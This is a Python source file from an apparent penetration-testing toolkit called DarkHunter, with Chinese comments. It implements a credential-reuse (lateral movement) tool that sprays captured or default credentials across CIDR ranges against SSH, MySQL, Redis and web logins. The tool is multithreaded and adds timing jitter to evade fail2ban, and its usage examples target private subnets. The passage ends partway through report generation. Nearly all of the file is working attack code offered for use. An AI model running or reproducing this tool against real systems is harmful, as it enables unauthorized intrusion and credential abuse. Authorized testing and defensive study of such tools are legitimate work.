#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""@Project : DarkHunter
@File    : brute/brute_reuse.py
@脚本说明: 凭据横移复用 (brute-reuse) CLI.

设计要点:
1. 输入: --cred user:pass[:source] 多次 / --from-hit hit.txt
   至少传一个; 两个都传则合并去重.
2. 输出: --target 走 address_tool.parse 支持 CIDR / 范围 / 单 IP / 逗号分隔多段.
3. 协议路由: port -> protocol (ssh / mysql / redis / web), 默认按端口猜, 可 --protocols 强制.
4. 复用 4 个现有 try_*_login:
   - ssh    -> brute.tools.ssh_tools.try_ssh_login
   - mysql  -> brute.tools.mysql_utils.try_mysql_login (no_split_handshake=False 保守)
   - redis  -> brute.tools.redis_utils.try_redis_login (username=None default)
   - web    -> brute.tools.web_utils.try_web_login (P0 默认 scheme=http, path=/,
              不带 vcode / csrf; 复杂表单 P1 再加 --web-* 参数)
5. 主循环: ThreadPoolExecutor + as_completed (跟现有 4 个 brute 一致),
   不走 recon.common.run_scan (LoginResult 4 态 vs ScanStatus 4 态 枚举名不同).
6. 4 态语义: SUCCESS (命中即停 / --all 收齐) / DENIED / UNREACHABLE / ERROR.
7. 落盘: tools.result_writer.save_result + mask_credential (跟现有 brute 对齐).
8. 退出码: 0 成功 (含无命中) / 1 落盘失败 / 2 参数错.
9. i18n: desc_key = brute_reuse_desc; 描述走 darkhunter.i18n.t() (本项目 §2.4 + §4).
10. 注册: darkhunter.subtool_registry.SUB_TOOLS (本项目统一调度).
"""
from __future__ import annotations

import argparse
import logging
import os
import random
import socket
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from functools import partial
from pathlib import Path
from typing import Dict, List, Optional, Tuple

# Make `python brute/brute_reuse.py` directly runnable (any CWD).
_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
_PROJECT_ROOT = os.path.dirname(_SCRIPT_DIR)
if _PROJECT_ROOT not in sys.path:
    sys.path.insert(0, _PROJECT_ROOT)

from brute.tools.credential_pool import (  # noqa: E402
    Credential,
    load_creds_from_file,
    parse_cred_args,
)
from brute.tools.login_result import LoginResult, LoginStatus  # noqa: E402
from tools.result_writer import mask_credential, save_result  # noqa: E402
from setting.color import env_disables_color, cprint  # noqa: E402  # codereview M3: GBK-safe print

# L3:日志配置走顶层入口 (dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger  # noqa: E402

configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100

# === 协议路由: port -> protocol ===
# 4 个现有 brute 的目标端口; 兼容 SSH alt / MySQL x / Redis Sentinel / Web 常见端口.
# 端口在 --ports 不传时, 默认走 DEFAULT_PORTS 列表.
PORT_PROTOCOL_MAP: Dict[int, str] = {
    # SSH (主端口 + 高位替代)
    22: "ssh",
    2222: "ssh",
    # MySQL (主 + x 协议)
    3306: "mysql",
    33060: "mysql",
    # Redis (主 + Sentinel + Cluster bus)
    6379: "redis",
    6380: "redis",
    16379: "redis",
    # Web (HTTP / HTTPS / 高位 alt)
    80: "web",
    443: "web",
    8000: "web",
    8080: "web",
    8443: "web",
    8888: "web",
    9090: "web",
    # P1 预留位: 注释列出, 不在默认端口列表里 (避免横移时无效连接)
    # 445 smb / 3389 rdp / 1433 mssql / 5432 postgres / 5984 couchdb / 9200 es
}

DEFAULT_PORTS = "22,3306,6379,8080,80,443,8000,8443,2222,6380,8888,9090,33060,16379"

# 各协议支持的元数据 — 描述 + 协议层 login 函数
_PROTOCOL_META = {
    "ssh": {"label": "SSH", "default_user_field": "username"},
    "mysql": {"label": "MySQL", "default_user_field": "username"},
    "redis": {"label": "Redis", "default_user_field": None},
    "web": {"label": "Web", "default_user_field": "username"},
}


# === 协议层函数延迟导入 (兼容 web_utils 报 ImportError) ===
def _try_import_protocols():
    """按需 import 4 个协议层 try_*_login.

    返回 dict: {"ssh": try_ssh_login, "mysql": ..., "redis": ..., "web": ...}
    缺哪个协议 (例如 web_utils 的某个依赖没装) 跳过, logger.warning.
    """
    funcs: Dict[str, object] = {}
    try:
        from brute.tools.ssh_tools import try_ssh_login  # noqa: E402
        funcs["ssh"] = try_ssh_login
    except Exception as e:
        logger.warning(f"[!] ssh 协议层导入失败 (跳过): {type(e).__name__}: {e}")
    try:
        from brute.tools.mysql_utils import try_mysql_login  # noqa: E402
        funcs["mysql"] = try_mysql_login
    except Exception as e:
        logger.warning(f"[!] mysql 协议层导入失败 (跳过): {type(e).__name__}: {e}")
    try:
        from brute.tools.redis_utils import try_redis_login  # noqa: E402
        funcs["redis"] = try_redis_login
    except Exception as e:
        logger.warning(f"[!] redis 协议层导入失败 (跳过): {type(e).__name__}: {e}")
    try:
        from brute.tools.web_utils import try_web_login  # noqa: E402
        funcs["web"] = try_web_login
    except Exception as e:
        # Python 3.8 没装 ddddocr 等可选依赖时, web_utils 会 ImportError, 优雅降级
        logger.warning(
            f"[!] web 协议层导入失败 (P0 跳过 web 协议): {type(e).__name__}: {e}"
        )
    return funcs


def _parse_ports(ports_str: str) -> List[int]:
    """解析 --ports 字符串 "22,3306,6379" / "22" / "22-25".

    :param ports_str: 用户传的端口串.
    :return: 去重保序的端口列表.
    :raises ValueError: 端口非法 / 越界.
    """
    if not ports_str:
        return []
    out: List[int] = []
    seen = set()
    for token in ports_str.split(","):
        token = token.strip()
        if not token:
            continue
        if "-" in token and token.count("-") == 1:
            a, b = token.split("-", 1)
            try:
                start, end = int(a), int(b)
            except ValueError:
                raise ValueError(f"--ports range 含非整数: {token!r}")
            if not (0 < start <= 65535 and 0 < end <= 65535 and start <= end):
                raise ValueError(f"--ports range 越界或反向: {token!r}")
            for p in range(start, end + 1):
                if p not in seen:
                    seen.add(p)
                    out.append(p)
        else:
            try:
                p = int(token)
            except ValueError:
                raise ValueError(f"--ports 含非整数 token: {token!r}")
            if not (0 < p <= 65535):
                raise ValueError(f"--ports 端口越界: {p}")
            if p not in seen:
                seen.add(p)
                out.append(p)
    return out


def _route_protocol(port: int, allowed: Optional[List[str]]) -> Optional[str]:
    """根据端口 + --protocols 过滤, 选协议.

    :param port: 目标端口.
    :param allowed: --protocols 列表 (None 表示全允许).
    :return: 协议名 (ssh / mysql / redis / web); 端口无对应协议返回 None.
    """
    proto = PORT_PROTOCOL_MAP.get(port)
    if proto is None:
        return None
    if allowed is not None and proto not in allowed:
        return None
    return proto


def _call_try_login(
    proto_funcs: Dict[str, object],
    proto: str,
    host: str,
    port: int,
    cred: Credential,
    timeout: int,
    web_success_string: Optional[str] = None,
    web_path: str = "/",
) -> LoginResult:
    """按协议路由, 调用对应的 try_*_login, 返回 LoginResult.

    :param proto_funcs: _try_import_protocols 返回的 {协议: 函数}.
    :param proto: ssh / mysql / redis / web.
    :param host: 目标 IP.
    :param port: 目标端口.
    :param cred: Credential(username/password/source).
    :param timeout: 单次连接超时秒.
    :param web_success_string: Web 横移命中特征串; 为空时 Web 分支直接 DENIED.
    :param web_path: Web 横移登录提交路径.
    :return: LoginResult; 协议层未导入或抛未知异常 -> LoginResult(UNREACHABLE/ERROR).
    """
    func = proto_funcs.get(proto)
    if func is None:
        return LoginResult(
            status=LoginStatus.UNREACHABLE,
            password=cred.password,
            error_msg=f"协议 {proto} 未导入 (跳过)",
        )
    try:
        if proto == "ssh":
            # try_ssh_login(host, port, username, password, timeout, delay)
            return func(host, port, cred.username, cred.password, timeout, 0)
        if proto == "mysql":
            # try_mysql_login(host, port, user, password, timeout, delay, no_split_handshake, no_split)
            return func(host, port, cred.username, cred.password, timeout, 0, False, True)
        if proto == "redis":
            # try_redis_login(host, port, password, timeout, delay, username, server_type, no_split)
            # P2-P2 (PLAUSIBLE → 修, 2026-06-29 brute codereview):
            # mysql/ssh 凭据横移到 redis 时, cred.username 通常是 mysql root / ssh user,
            # 但 redis_brute 直跑默认 username=None (Redis 5.x AUTH pass 单密码格式)。
            # 强制 None 跟直跑对齐 — 避免把 ssh 的 user 当成 redis ACL user 投 6.x AUTH user pass。
            # 注: 真有 redis ACL 凭据需 username 时, 应走 redis_brute 直跑 (--cred 不支持 ACL)。
            return func(host, port, cred.password, timeout, 0, None, "auto", True)
        if proto == "web":
            # v2.3.0 codereview B-003:web 横移 hardcode success_status=200 + success_string=None 会导致
            # try_web_login 把任何 200 响应判 SUCCESS → 大量 false-positive。
            # 修复:web 横移必须 caller 显式传 --web-success-string (登录后特征路径/dashboard 等)
            # 才合理;若没有 success_string,直接 hard-fail DENIED,而不是启发式猜"200 就是命中"。
            if not web_success_string:
                return LoginResult(
                    status=LoginStatus.DENIED,
                    password=cred.password,
                    error_msg="web 横移必须 --web-success-string 才能判命中 (避免 200 误报)",
                )
            return func(
                host, port,
                scheme="http", method="POST", path=web_path or "/",
                user=cred.username, password=cred.password,
                user_field="username", pass_field="password",
                body_format="form",
                success_status=200,
                success_string=web_success_string,
                follow_redirects=True,
                timeout=timeout, delay=0, verify_ssl=False,
            )
    except (socket.timeout, OSError) as e:
        return LoginResult(
            status=LoginStatus.UNREACHABLE,
            password=cred.password,
            error_msg=f"网络错: {type(e).__name__}: {e}",
        )
    except Exception as e:
        return LoginResult(
            status=LoginStatus.ERROR,
            password=cred.password,
            error_msg=f"{proto} 协议异常: {type(e).__name__}: {e}",
        )
    # 不应到达这里
    return LoginResult(
        status=LoginStatus.ERROR,
        password=cred.password,
        error_msg=f"未知协议分支: {proto}",
    )


def _validate_runtime_args(args) -> None:
    """startup 参数校验 (跟 redis_brute / scan_subdomain 一致)."""
    if args.threads < 1:
        logger.error(f"--threads 必须 >= 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 >= 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 >= 1, 实际 {args.max_errors}")
        sys.exit(2)


def _ensure_stderr_handler() -> None:
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler.

    与 mysql/ssh/redis/web_brute 同款 (跟项目 4 件套对齐).
    """
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        # 强制 UTF-8 防 GBK 下中文/Unicode replacement 报错
        os.environ.setdefault("PYTHONIOENCODING", "utf-8")
        try:
            sys.stderr.reconfigure(encoding="utf-8")  # type: ignore[attr-defined]
        except Exception as e:
            logger.debug(f"sys.stderr reconfigure utf-8 failed (codepage stays default): {type(e).__name__}: {e}")
        logging.basicConfig(
            level=logging.INFO,
            format="%(asctime)s %(levelname)s %(name)s: %(message)s",
            datefmt="%H:%M:%S",
            stream=sys.stderr,
        )


def _set_log_level(args) -> None:
    """按 --verbose / --quiet 三档调 root logger level.

    - 默认: WARNING (只显示命中 + WARNING/ERROR)
    - --verbose: INFO (显示进度日志 + ETA)
    - --quiet: CRITICAL (完全静音)
    """
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染)."""
    parser = argparse.ArgumentParser(
        prog="brute-reuse",
        description=(
            "凭据横移复用: 一个或多个命中凭据 (--cred / --from-hit), "
            "自动投到目标网段的所有支持端口 (SSH/MySQL/Redis/Web)."
        ),
        epilog=(
            "示例 (Round 0 推荐配置):\n"
            "  ① 单凭据 + 单 IP:      python darkhunter.py brute-reuse --cred root:666888 --target 192.168.88.66 --ports 22,3306,6379\n"
            "  ② 落盘文件 + 网段:     python darkhunter.py brute-reuse --from-hit found.txt --target 192.168.88.0/24 --ports 22,3306\n"
            "  ③ 仅 SSH + 高并发:     python darkhunter.py brute-reuse --cred admin:admin --target 10.0.0.0/24 --protocols ssh -t 30\n"
            "  ④ 落盘 + 慢网 + 静默:  python darkhunter.py brute-reuse --from-hit found.txt --target 192.168.88.66 -v --delay 0.2 --output reuse.txt\n"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--cred", action="append", default=None,
        help="凭据 (可多次传), 格式 user:pass[:source]. 例: --cred root:666888 --cred admin:admin:test",
    )
    parser.add_argument(
        "--from-hit", dest="from_hit", default=None,
        help="result_writer 落盘文件, 自动提取 user/username + pass/password 键值对.",
    )
    parser.add_argument(
        "-H", "--target", required=True,
        help="目标网段/IP (走 address_tool.parse): 单 IP / CIDR / 范围 / 逗号多段.",
    )
    parser.add_argument(
        "--ports", default=DEFAULT_PORTS,
        help=f"目标端口列表 (逗号分隔, 支持范围). 默认: TOP 凭据端口 ({DEFAULT_PORTS}).",
    )
    parser.add_argument(
        "--protocols", default=None,
        help="强制协议白名单 (逗号分隔). 例: --protocols ssh,mysql. 默认: 按端口自动路由.",
    )
    parser.add_argument(
        "-t", "--threads", type=int, default=20,
        help="并发线程数 (默认 20; 横移场景 10-30 推荐).",
    )
    parser.add_argument(
        "--timeout", type=int, default=5,
        help="单次连接超时秒 (默认 5; 内网 3s 足够, WAN/慢网 5-10s).",
    )
    parser.add_argument(
        "--delay", type=float, default=0.1,
        help="每次尝试间隔秒数 (per-worker jitter +/-30 percent, 默认 0.1, 横移要慢防 fail2ban).",
    )
    parser.add_argument(
        "--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
        help=f"连续协议错误上限 (默认 {MAX_ERRORS_DEFAULT}, 达上限自动停).",
    )
    parser.add_argument(
        "--all", action="store_true",
        help="收齐所有命中 (默认: 第一个 SUCCESS 即停, 跟现有 4 个 brute 对齐).",
    )
    parser.add_argument(
        "--output", default=None,
        help="保存命中凭据到文件 (POSIX 0600 + Windows icacls, 跟 result_writer 对齐).",
    )
    parser.add_argument(
        "-v", "--verbose", action="store_true",
        help="显示进度日志 + ETA (默认只看命中 + WARNING/ERROR).",
    )
    parser.add_argument(
        "--quiet", action="store_true",
        help="完全静音 (logging.disable CRITICAL).",
    )
    parser.add_argument(
        "--no-color", action="store_true",
        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量).",
    )
    parser.add_argument(
        "--report", choices=["html", "json", "md"], default=None,
        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)",
    )
    # === P0-2 chain flag: 把 fingerprint / port-scan 结果当种子自动横移 ===
    parser.add_argument(
        "--from-fingerprint", dest="from_fingerprint", metavar="PATH", default=None,
        help="读 scan-fingerprint 输出 (JSONL 或纯文本), 把命中 CMS 当种子自动横移",
    )
    parser.add_argument(
        "--from-port-scan", dest="from_port_scan", metavar="PATH", default=None,
        help="读 scan-port 输出 (JSONL 或纯文本), 把端口服务映射当种子",
    )
    parser.add_argument(
        "--max-pivot-targets", dest="max_pivot_targets", type=int, default=10,
        help="横移目标上限 (默认 10, 防误爆整个网段)",
    )
    # === v2.3.0 codereview B-003: web 横移必填参数 (避免 status=200 启发式假阳) ===
    parser.add_argument(
        "--web-success-string", dest="web_success_string", default=None,
        help="Web 横移命中特征串 (登录后页面含此串即 SUCCESS)。必填:不传时 web 协议全部 DENIED, "
             "避免 '200 OK' 启发式把未授权访问误判为命中。",
    )
    parser.add_argument(
        "--web-path", dest="web_path", default="/",
        help="Web 横移登录提交路径 (默认 /, 常见 /login /admin/login)",
    )
    return parser


def main() -> int:
    """CLI 入口: 参数解析 -> 凭据加载 -> 协议路由 -> ThreadPoolExecutor 横移 -> 落盘.

    :return: 退出码 (0 成功/无命中, 2 参数错, 1 落盘异常 — 跟项目其它 CLI 风格一致).
    """
    parser = build_parser()
    args = parser.parse_args()

    # 颜色开关
    if args.no_color or env_disables_color():
        try:
            from setting.color import set_enabled
            set_enabled(False)
        except Exception as e:
            logger.debug(f"setting.color.set_enabled(False) failed (color stays default): {type(e).__name__}: {e}")

    _ensure_stderr_handler()
    _set_log_level(args)
    _validate_runtime_args(args)

    # === 1. 加载凭据 ===
    creds: List[Credential] = []
    try:
        creds.extend(parse_cred_args(args.cred))
    except ValueError as e:
        logger.error(f"--cred 解析失败: {e}")
        sys.exit(2)
    if args.from_hit:
        try:
            creds.extend(load_creds_from_file(args.from_hit))
        except FileNotFoundError as e:
            logger.error(str(e))
            sys.exit(2)

    # === P0-2 chain: --from-fingerprint / --from-port-scan 触发种子导入 ===
    # 把 scan-fingerprint / scan-port 命中记录的 CMS / service 当 pivot_table
    # 入口, 走 apply_default_creds 自动扩 creds 列表 (跟现有凭据合并去重).
    # 注意: creds 是 Credential 对象 list, 不能直接 extend (u, p) tuple, 走 _seed_creds helper.
    def _seed_creds(user_pass_pairs):
        """(user, pass) tuple 列表 -> Credential 列表."""
        from brute.tools.credential_pool import Credential
        out = []
        for u, p in (user_pass_pairs or []):
            if u is None or p is None:
                continue
            try:
                out.append(Credential(
                    username=str(u), password=str(p),
                    source="from-pivot",
                ))
            except Exception as e:
                logger.debug(f"[chain] Credential 构建失败 (跳过): {type(e).__name__}: {e}")
        return out

    _extra_added = 0
    if getattr(args, 'from_fingerprint', None) or getattr(args, 'from_port_scan', None):
        try:
            import json as _json
            from recon.tools.pivot_table import apply_default_creds
            from tools.audit_log import log_chain_event
        except Exception as e:
            logger.debug(f"[chain] pivot/audit import 失败 (跳过种子导入): {e}")
        else:
            # 截断: --max-pivot-targets 默认 10
            _max_targets = max(1, int(getattr(args, 'max_pivot_targets', 10) or 10))
            _seen_cms: set = set()  # 同 CMS 不重复扩 creds (同一 cms 多个 target 也只算 1 次)

            def _scan_seed_file(path, source_flag, kind):
                """读 JSONL / 纯文本, 提取 (cms_or_service, target) -> 扩 creds.

                kind: 'fp' (fingerprint) 期望 "CMS: X version: Y" 或 "X Y";
                      'port' (port-scan)   期望 "host:port service/version" 或 "host:port service"
                """
                try:
                    _p = Path(path)
                except Exception:
                    return 0
                if not _p.exists():
                    logger.debug(f"[chain] --{source_flag.lstrip('-')} 文件不存在: {path}")
                    return 0
                added = 0
                try:
                    for _line in _p.read_text(encoding="utf-8", errors="ignore").splitlines():
                        _line = _line.strip()
                        if not _line or _line.startswith("#"):
                            continue
                        # 先试 JSON
                        _cms = _version = _target = None
                        if _line.startswith("{") and _line.endswith("}"):
                            try:
                                _rec = _json.loads(_line)
                            except _json.JSONDecodeError:
                                _rec = None
                            if isinstance(_rec, dict):
                                if kind == "fp":
                                    _cms = (_rec.get("cms") or _rec.get("cms_name")
                                            or _rec.get("fingerprint") or "")
                                    _version = _rec.get("version") or ""
                                    _target = (_rec.get("target") or _rec.get("host_port")
                                               or _rec.get("host") or "")
                                else:  # port
                                    _cms = (_rec.get("service") or _rec.get("cms")
                                            or _rec.get("service_name") or "")
                                    _version = _rec.get("version") or ""
                                    _target = (_rec.get("target") or _rec.get("host_port")
                                               or _rec.get("host") or "")
                        else:
                            # 纯文本: 启发式
                            if kind == "fp":
                                # "host:port CMS: RuoYi version: 4.6.1" / "RuoYi 4.6.1"
                                if "CMS:" in _line:
                                    _tail = _line.split("CMS:", 1)[1].strip()
                                    if "version:" in _tail:
                                        _cms, _, _version = _tail.partition("version:")
                                        _cms = _cms.strip()
                                        _version = _version.strip()
                                    else:
                                        _cms = _tail.strip()
                                else:
                                    parts = _line.split()
                                    if parts:
                                        _cms = parts[0]
                                        if len(parts) > 1:
                                            _version = parts[1]
                                # target 不强求 (后续 brute 仅用 creds)
                                _target = ""
                            else:  # port
                                # "192.168.88.66:3306 MySQL/5.7.30" / "192.168.88.66:3306 MySQL"
                                parts = _line.split()
                                if len(parts) >= 2:
                                    _target = parts[0]
                                    rest = parts[1]
                                    if "/" in rest:
                                        _cms, _, _version = rest.partition("/")
                                        _cms = _cms.strip()
                                        _version = _version.strip()
                                    else:
                                        _cms = rest.strip()
                        if not _cms:
                            continue
                        _cms_norm = str(_cms).strip()
                        _version_norm = str(_version or "").strip()
                        if not _cms_norm:
                            continue
                        # pivot_table.creds (对同一 cms 只扩一次, 防多 target 重复)
                        _cms_key = (_cms_norm, _version_norm)
                        if _cms_key in _seen_cms:
                            continue
                        # 限 --max-pivot-targets (按 CMS 名, 非 raw cred, 防误爆)
                        if len(_seen_cms) + 1 > _max_targets:
                            break
                        try:
                            _creds_list = apply_default_creds(_cms_norm, _version_norm or None)
                        except Exception as e:
                            # v2.3.0 codereview B-007: 失败时**不**加入 _seen_cms,
                            # 让后续同 cms 命中能重试(临时错: 网络/import 异常可能下次成功)
                            logger.debug(f"[chain] apply_default_creds 失败 ({_cms_norm}): {e}")
                            _creds_list = []
                        # 仅在 apply_default_creds 成功后 (or 永久空) 才加入 seen
                        if _creds_list:
                            _seen_cms.add(_cms_key)
                        if not _creds_list:
                            log_chain_event(
                                source_flag,
                                str(_target or args.target or ""),
                                f"{_cms_norm} {_version_norm}".strip(),
                                [],
                                'denied',
                                {'reason': 'no_default_creds', 'kind': kind},
                            )
                            continue
                        _new = _seed_creds(_creds_list)
                        # 跟现有 creds 去重 (按 user/pass)
                        _existing = {(c.username, c.password) for c in creds}
                        _unique = [c for c in _new if (c.username, c.password) not in _existing]
                        creds.extend(_unique)
                        added += len(_unique)
                        log_chain_event(
                            source_flag,
                            str(_target or args.target or ""),
                            f"{_cms_norm} {_version_norm}".strip(),
                            _creds_list,
                            'pivot_started',
                            {'kind': kind, 'added_creds': len(_unique)},
                        )
                except Exception as e:
                    logger.debug(f"[chain] --{source_flag.lstrip('-')} 解析失败: {e}")
                return added

            if getattr(args, 'from_fingerprint', None):
                _extra_added += _scan_seed_file(
                    args.from_fingerprint, '--from-fingerprint', 'fp',
                )
            if getattr(args, 'from_port_scan', None):
                _extra_added += _scan_seed_file(
                    args.from_port_scan, '--from-port-scan', 'port',
                )
            if _extra_added:
                try:
                    cprint(
                        f"[chain] --from-fingerprint / --from-port-scan 合并后新增 {_extra_added} 条凭据 (CMS 命中 {len(_seen_cms)}/{_max_targets})",
                        color='green',
                    )
                except Exception:
                    logger.info(
                        f"[chain] --from-fingerprint / --from-port-scan 合并后新增 "
                        f"{_extra_added} 条凭据 (CMS 命中 {len(_seen_cms)}/{_max_targets})"
                    )

    if not creds:
        logger.error("未提供凭据 (--cred 至少 1 条 或 --from-hit 1 个文件)")
        sys.exit(2)
    logger.info(f"加载凭据 {len(creds)} 条 (来源: "
                f"{sum(1 for c in creds if c.source == 'cli')} cli / "
                f"{sum(1 for c in creds if c.source.startswith('from-hit'))} from-hit)")

    # === 2. 解析目标网段 ===
    try:
        from recon.tools.address_tool import parse as parse_addrs
    except ImportError as e:
        logger.error(f"address_tool 导入失败: {e}")
        sys.exit(2)
    try:
        # 单主机启发式: 含字母走域名直通 (跟 scan_fingerprint / scan_dir 对齐),
        # 否则走 address_tool.parse 支持 CIDR / 范围 / 逗号多段.
        # 域名不算 IP, 但 TCP 连接 (socket.create_connection) 会自动 DNS 解析,
        # 所以无需预解析成 IP. P1: IDN / 国际化域名.
        target_str = args.target.strip()
        if any(c.isalpha() for c in target_str):
            targets = [target_str]
        else:
            targets = parse_addrs(target_str)
    except ValueError as e:
        logger.error(f"--target 解析失败: {e}")
        sys.exit(2)
    if not targets:
        logger.error("--target 解析为空")
        sys.exit(2)
    logger.info(f"目标主机 {len(targets)} 个 ({targets[0]} ... {targets[-1]})")

    # === 3. 解析端口 + 协议白名单 ===
    try:
        ports = _parse_ports(args.ports)
    except ValueError as e:
        logger.error(str(e))
        sys.exit(2)
    if not ports:
        logger.error("--ports 解析为空")
        sys.exit(2)
    protocols_allowed: Optional[List[str]] = None
    if args.protocols:
        protocols_allowed = [p.strip() for p in args.protocols.split(",") if p.strip()]
        for p in protocols_allowed:
            if p not in _PROTOCOL_META:
                logger.error(f"--protocols 未知协议: {p} (允许: {list(_PROTOCOL_META)})")
                sys.exit(2)

    # === 4. 协议层导入 + 笛卡尔积构造任务 ===
    proto_funcs = _try_import_protocols()
    if not proto_funcs:
        logger.error("所有协议层都导入失败, 没法横移 (检查依赖)")
        sys.exit(2)

    tasks: List[Tuple[Credential, str, int, Optional[str]]] = []
    for cred in creds:
        for host in targets:
            for port in ports:
                proto = _route_protocol(port, protocols_allowed)
                if proto is None:
                    continue
                if proto not in proto_funcs:
                    # 协议未导入 (web 常见) -> 跳过
                    continue
                tasks.append((cred, host, port, proto))
    if not tasks:
        logger.error(
            f"无有效任务 (targets={len(targets)}, ports={len(ports)}, "
            f"protocols_allowed={protocols_allowed or 'auto'}, "
            f"imported={list(proto_funcs)})"
        )
        sys.exit(2)
    logger.info(
        f"构造任务 {len(tasks)} 个 "
        f"(凭据 {len(creds)} x 主机 {len(targets)} x 端口 {len(ports)}, "
        f"过滤后生效)"
    )

    # === 5. 横移主循环: ThreadPoolExecutor + as_completed ===
    # 跟 mysql/redis/ssh_brute 一致: 不用 recon.common.run_scan (LoginResult vs ScanStatus 枚举名不同).
    found: List[Tuple[Credential, str, int, str]] = []  # (cred, host, port, proto)
    error_count = 0
    completed = 0
    stop_flag = False
    start_time = time.time()
    worker_delay = args.delay
    worker_timeout = args.timeout
    worker_web_success_string = args.web_success_string
    worker_web_path = args.web_path

    def _worker(cred_arg: Credential, host_arg: str, port_arg: int,
                proto_arg: str) -> LoginResult:
        """执行单个横移登录任务.

        :param cred_arg: 当前投递的凭据.
        :param host_arg: 当前目标主机.
        :param port_arg: 当前目标端口.
        :param proto_arg: 当前协议名.
        :return: 协议层返回的 LoginResult.
        """
        # per-worker jitter (跟现有 4 个 brute 一致)
        if worker_delay > 0:
            time.sleep(worker_delay * random.uniform(0.7, 1.3))
        return _call_try_login(proto_funcs, proto_arg, host_arg, port_arg,
                               cred_arg, worker_timeout,
                               worker_web_success_string, worker_web_path)

    label = f"brute-reuse (targets={len(targets)} ports={len(ports)} creds={len(creds)})"
    logger.info(f"开始横移 {label}, 任务:{len(tasks)}, 线程:{args.threads}")

    try:
        with ThreadPoolExecutor(max_workers=args.threads) as ex:
            future_to_task = {
                ex.submit(_worker, c, h, p, proto): (c, h, p, proto)
                for (c, h, p, proto) in tasks
            }
            for future in as_completed(future_to_task):
                if stop_flag:
                    for f in future_to_task:
                        f.cancel()
                    break
                c, h, p, proto = future_to_task[future]
                completed += 1
                try:
                    result: LoginResult = future.result()
                except Exception as e:
                    logger.error(
                        f"future.result() 异常 ({h}:{p} {proto}): "
                        f"{type(e).__name__}: {e}"
                    )
                    error_count += 1
                    continue

                if result.status is LoginStatus.SUCCESS:
                    masked = mask_credential(c.password)
                    label_meta = _PROTOCOL_META.get(proto, {}).get("label", proto)
                    # v3.0 codereview B-004: 跟 mysql/ssh SUCCESS msg 模板对齐
                    # (用户名: {user} | 密码: {masked}), 避免 brute_runner._PASSWORD_MSG_PATTERNS 兜底正则漏匹配
                    msg = (
                        f"[+] {h}:{p}  hit ({label_meta} 用户名: {c.username} | "
                        f"密码: {masked} from {c.source})"
                    )
                    logger.info(msg)
                    # stdout 也打印 (跟 run_brute 一致)
                    if not args.quiet:
                        cprint(msg)
                    found.append((c, h, p, proto))
                    if not args.all:
                        stop_flag = True
                elif result.status is LoginStatus.ERROR:
                    error_count += 1
                    if error_count <= 5:
                        logger.warning(
                            f"协议错误 ({error_count}/{args.max_errors}) "
                            f"{h}:{p} {proto}: {result.error_msg}"
                        )
                    if error_count >= args.max_errors:
                        logger.error(f"{label} 连续协议错误, 终止")
                        stop_flag = True
                elif result.status is LoginStatus.UNREACHABLE:
                    # 网络层错不计入 error_count, 跟项目其它 brute 一致
                    if completed <= 5:
                        logger.debug(
                            f"网络不可达 {h}:{p} {proto}: {result.error_msg}"
                        )

                # 进度日志 (每 50 完成 或 完成时)
                if args.verbose and (completed % 50 == 0 or completed == len(tasks)):
                    elapsed = time.time() - start_time
                    eta_str = ""
                    if completed >= 5 and elapsed > 0:
                        remaining = max(0, len(tasks) - completed)
                        rate = completed / elapsed
                        eta_sec = remaining / rate if rate > 0 else 0
                        if eta_sec < 60:
                            eta_str = f"  剩余 ~{eta_sec:.0f}s"
                        elif eta_sec < 3600:
                            eta_str = f"  剩余 ~{eta_sec/60:.1f}min"
                        else:
                            eta_str = f"  剩余 ~{eta_sec/3600:.1f}h"
                    logger.info(
                        f"进度: {completed}/{len(tasks)}  "
                        f"耗时 {elapsed:.1f}s  "
                        f"命中:{len(found)}  错误:{error_count}{eta_str}"
                    )
    except KeyboardInterrupt:
        # 跟现有 brute 一致: Ctrl+C 不干净退出 (P0 不改造, 见方案 §3.4 安全约束)
        logger.warning("Ctrl+C 中断 (本 CLI 不做干净退出, 跟 mysql/ssh/redis_brute 一致)")
        sys.exit(130)

    elapsed = time.time() - start_time
    if not found:
        logger.info(
            f"扫描完成, 未发现新命中 ({label}, 耗时 {elapsed:.1f}s)"
        )
    else:
        logger.info(
            f"扫描完成, 命中 {len(found)} 个 (耗时 {elapsed:.1f}s)"
        )

    # === 6. 落盘 ===
    if args.output and found:
        parent = Path(args.output).parent
        if str(parent) and not parent.is_dir():
            logger.error(f"--output 父目录不存在: {parent}")
            return 1
        try:
            for c, h, p, proto in found:
                masked = mask_credential(c.password)
                label_meta = _PROTOCOL_META.get(proto, {}).get("label", proto)
                line = (
                    f"{c.source} -> {h}:{p}  {label_meta}  "
                    f"cred({c.username}/{masked})"
                )
                save_result(args.output, line)
            logger.info(f"结果已保存至 {args.output} ({len(found)} 条)")
        except Exception as e:
            logger.error(f"落盘失败: {type(e).__name__}: {e}")
            return 1

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'target', None) or str(args)
            _metadata = {
                'tool': 'brute-reuse',
                'target_range': str(_target),
